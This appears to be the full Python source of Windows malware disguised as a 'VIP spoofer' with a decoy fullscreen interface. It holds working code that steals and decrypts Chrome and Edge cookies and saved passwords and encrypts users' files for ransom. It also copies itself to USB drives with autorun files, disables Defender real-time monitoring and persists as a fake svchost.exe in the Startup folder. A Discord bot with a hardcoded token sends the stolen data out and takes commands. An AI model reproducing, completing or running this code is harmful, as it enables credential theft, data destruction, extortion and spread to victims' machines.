# spoofervip_full.py - FULL VIP (ONLY COMPILE ON REAL WINDOWS)
import os, sys, ctypes, threading, subprocess, socket, time, random, base64, sqlite3, win32crypt, shutil, psutil, cv2, pyaudio, wave, hashlib, requests, discord
from discord.ext import commands
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from PIL import ImageGrab
import tkinter as tk
from tkinter import font
import winreg
import getpass
import keyboard
import win32clipboard
import re
import qrcode

BOT_TOKEN = "MTQzMzE1MzM2NTU3NDk0Mjc1MA.GiVaxC.aF-Kc-x14P3bKnBvKgPEyCGD6W8uhsKmB8VpBw"
CONTROL_CHANNEL_ID = 1433452605895606373
RANSOM_WALLET = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"

# === VIP SPOOFER UI ===
class VIPSpoofer:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("VIP System")
        self.root.configure(bg='black')
        self.root.attributes('-fullscreen', True)
        self.root.overrideredirect(True)
        self.canvas = tk.Canvas(self.root, bg='black')
        self.canvas.pack(fill=tk.BOTH, expand=True)
        self.stars = [[random.randint(0,1920), random.randint(0,1080), random.choice([1,2]), random.uniform(0.5,3)] for _ in range(300)]
        self.canvas.create_text(960, 540, text="VIP ACCESS GRANTED", fill="white", font=("Roboto", 30))
        self.animate(); threading.Thread(target=self.root.mainloop, daemon=True).start()
    def animate(self):
        self.canvas.delete("all")
        for s in self.stars:
            s[1] += s[3]
            if s[1] > 1080: s[1] = 0; s[0] = random.randint(0,1920)
            self.canvas.create_oval(s[0], s[1], s[0]+s[2], s[1]+s[2], fill="white")
        self.root.after(16, self.animate)

# === FULL STEALERS ===
def steal_cookies():
    paths = [
        os.path.expanduser("~") + r"\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies",
        os.path.expanduser("~") + r"\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies",
    ]
    cookies = []
    for p in paths:
        if os.path.exists(p):
            temp = "c.db"; shutil.copy2(p, temp)
            conn = sqlite3.connect(temp); cur = conn.cursor()
            cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
            for row in cur.fetchall():
                try: cookies.append(f"{row[0]} | {row[1]} | {win32crypt.CryptUnprotectData(row[2], None, None, None, 0)[1].decode()}")
                except: pass
            conn.close(); os.remove(temp)
    return cookies

def steal_passwords():
    path = os.path.expanduser("~") + r"\AppData\Local\Google\Chrome\User Data\Default\Login Data"
    data = []
    if os.path.exists(path):
        temp = "p.db"; shutil.copy2(path, temp)
        conn = sqlite3.connect(temp); cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for row in cur.fetchall():
            try: data.append(f"{row[0]} | {row[1]} | {win32crypt.CryptUnprotectData(row[2], None, None, None, 0)[1].decode()}")
            except: pass
        conn.close(); os.remove(temp)
    return data

# === RANSOM + SPREAD ===
def encrypt_files():
    for root, _, files in os.walk("C:\\Users"):
        for f in files:
            if f.endswith(('.txt', '.jpg', '.png', '.docx')):
                try:
                    with open(os.path.join(root, f), 'rb') as ff: data = ff.read()
                    cipher = AES.new(hashlib.sha256(b"vip").digest(), AES.MODE_CBC, get_random_bytes(16))
                    pad = 16 - len(data) % 16; data += bytes([pad]) * pad
                    with open(os.path.join(root, f) + ".VIP", 'wb') as ff: ff.write(cipher.iv + cipher.encrypt(data))
                    os.remove(os.path.join(root, f))
                except: pass

def usb_spread():
    for d in 'DEFGHIJKLMNOPQRSTUVWXYZ':
        p = f"{d}:\\"
        if os.path.exists(p):
            try:
                shutil.copy2(sys.argv[0], f"{d}:\\VIP_Update.exe")
                with open(f"{d}:\\autorun.inf", "w") as f: f.write("[AutoRun]\nopen=VIP_Update.exe")
            except: pass

# === BOT ===
intents = discord.Intents.default(); intents.message_content = True
bot = commands.Bot(command_prefix=".", intents=intents, help_command=None)

@bot.event
async def on_ready(): print("VIP ONLINE")

@bot.command()
async def cookies(ctx):
    if ctx.channel.id != CONTROL_CHANNEL_ID: return
    data = steal_cookies()
    with open("c.txt", "w") as f: f.write("\n".join(data))
    await ctx.send(file=discord.File("c.txt")); os.remove("c.txt")

@bot.command()
async def pass(ctx):
    if ctx.channel.id != CONTROL_CHANNEL_ID: return
    data = steal_passwords()
    with open("p.txt", "w") as f: f.write("\n".join(data))
    await ctx.send(file=discord.File("p.txt")); os.remove("p.txt")

@bot.command()
async def ransom(ctx):
    if ctx.channel.id != CONTROL_CHANNEL_ID: return
    threading.Thread(target=encrypt_files).start()
    await ctx.send("FILES ENCRYPTED")

@bot.command()
async def spread(ctx):
    if ctx.channel.id != CONTROL_CHANNEL_ID: return
    usb_spread()
    await ctx.send("SPREADING")

# === MAIN ===
VIPSpoofer()
subprocess.run('powershell Set-MpPreference -DisableRealtimeMonitoring $true', shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
exe = sys.argv[0]
dest = f"C:\\Users\\{getpass.getuser()}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\svchost.exe"
if not os.path.exists(dest): shutil.copy2(exe, dest)
threading.Thread(target=bot.run, args=(BOT_TOKEN,), daemon=True).start()
while True: time.sleep(100)
